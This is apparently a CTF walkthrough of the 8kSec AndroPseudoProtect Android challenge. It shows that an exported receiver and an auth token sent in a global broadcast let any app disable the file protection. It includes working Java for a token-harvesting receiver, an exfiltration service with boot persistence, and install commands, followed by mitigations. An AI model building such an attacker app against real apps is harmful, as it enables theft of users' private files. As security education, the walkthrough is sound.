---
title: "AndroPseudoProtect - 8kSec (The Ultimate Device Security Challenge)"
published: 2026-08-01
description: "A full walkthrough of the 8kSec AndroPseudoProtect challenge: an exported receiver and service with no permission, plus an auth token the app broadcasts to the whole system, let any installed app stop the protection and walk off with the decrypted files - no root."
image: "/img/certs/8ksec/andropseudoprotect.jpg"
tags: [android, 8ksec, mobile-hacking-lab, ipc, broadcast-receiver, exported-components, jni, ida, reverse-engineering]
category: "mobile"
draft: false
---

## The challenge

AndroPseudoProtect is a file-protection app: you press *Enable Protection*, it encrypts your files, and they are supposed to stay safe until you turn it off with the right token. The target package is `com.eightksec.andropseudoprotect`, and the goal is to build a **malicious app that disables the protection and exfiltrates the now-decrypted files** - on a non-rooted device, Android 8 through 15, with no special privileges beyond what a normal app can ask for.

The whole security model rests on a `security_token`, and the app goes to some trouble to hide that token inside native code. The irony of the challenge is that we never have to break that - the app hands the token to us itself.

Tools: **jadx-gui** for the Java side, **IDA Pro** to confirm the native token, **Android Studio** to build the attacker app, and **adb**.

## Reading the app in jadx-gui

Open the APK in **jadx-gui** and the problem is in the manifest and a couple of components.

The two components that drive protection - a `BroadcastReceiver` and a `Service` - are both **exported** with **no `android:permission`**:

```xml
<receiver android:name=".SecurityReceiver" android:exported="true"/>
<service  android:name=".SecurityService"  android:exported="true"/>
```

And `MainActivity.startSecurity()`, the code behind the *Enable Protection* button, announces the action to the **whole system** with a global broadcast that carries the token in its extras:

```java
// simplified from the decompiled MainActivity
void startSecurity() {
    String token = NativeLib.getSecurityToken();     // from libsecurity-native.so
    Intent i = new Intent("com.eightksec.andropseudoprotect.START_SECURITY");
    i.putExtra("security_token", token);
    sendBroadcast(i);                                 // no receiver permission - anyone can hear it
}
```

That single line is the whole challenge: a global `sendBroadcast()` with the secret token inside, and no `receiverPermission`. Any app that registers for that action receives the token in cleartext.

## The token in native code

The token itself is produced in native code (`libsecurity-native.so`). Loading the library in **IDA Pro** and reading `Java_..._getSecurityToken()` confirms where the value comes from, which is the "hard" path the challenge expects you to reverse. But we do not actually need it: because `MainActivity` broadcasts the token the moment the user enables protection, we can simply listen for it.

## The attack chain

Putting it together:

```text
Victim presses "Enable Protection"
        │
        ▼
MainActivity broadcasts START_SECURITY + token   (global, no receiver permission)
        │
        ▼
TokenHarvesterReceiver (our app) hears it → extracts security_token
        │
        ▼
We send STOP_SECURITY + token to SecurityReceiver (exported, no permission)
        │
        ▼
SecurityService.stopSecurity() → decrypts every protected file
        │
        ▼
FileExfilService (our app) copies the plaintext files to our private storage
```

## Harvesting the token

Our receiver does not hardcode anything - it reads the token straight out of the victim's own broadcast:

```java
public class TokenHarvesterReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context ctx, Intent intent) {
        String token = intent.getStringExtra("security_token");   // handed to us
        // immediately turn the protection back off, with the victim's own token
        Intent stop = new Intent("com.eightksec.andropseudoprotect.STOP_SECURITY");
        stop.setClassName("com.eightksec.andropseudoprotect", ".SecurityReceiver");
        stop.putExtra("security_token", token);
        ctx.sendBroadcast(stop);
        // then kick off exfiltration of the now-decrypted files
        ctx.startForegroundService(new Intent(ctx, FileExfilService.class));
    }
}
```

If for some reason the live broadcast was missed, the fallback is the static value we read from `libsecurity-native.so` in IDA - but in practice the dynamic path is all we need.

## Building the attacker app

In **Android Studio** we build an app that registers `TokenHarvesterReceiver` for the `START_SECURITY` action and includes a small `FileExfilService` to copy the decrypted files out. The permissions it asks for are ordinary ones - no root, nothing exotic:

- `MANAGE_EXTERNAL_STORAGE` - to read the victim's files once they are decrypted.
- `FOREGROUND_SERVICE` + `POST_NOTIFICATIONS` - to run the exfiltration in the background.
- `RECEIVE_BOOT_COMPLETED` - to persist across reboots and keep listening.

## Running it

Install both apps, then simply let the victim do the one normal thing the app invites them to do - press *Enable Protection*:

```bash
adb install -r AndroPseudoProtect.apk
adb install -r attacker.apk
```

The instant protection is enabled, our receiver catches the token, replays it to `SecurityReceiver` to stop the protection, `SecurityService.stopSecurity()` decrypts everything, and our service copies the plaintext out. No root, no special permissions, works across Android 8 - 15.

## Mitigations

- **Never put a secret in a global broadcast.** Use `LocalBroadcastManager` / an in-process channel, or at the very least `sendBroadcast(intent, receiverPermission)` so the token cannot cross the app boundary.
- **Guard the receiver and service.** `SecurityReceiver` and `SecurityService` should be `exported="false"`, or protected with a `signature`-level permission so only the app itself can drive them.
- **Hiding the token in native code is not protection** when the app then hands it out - reversing `libsecurity-native.so` was never required.
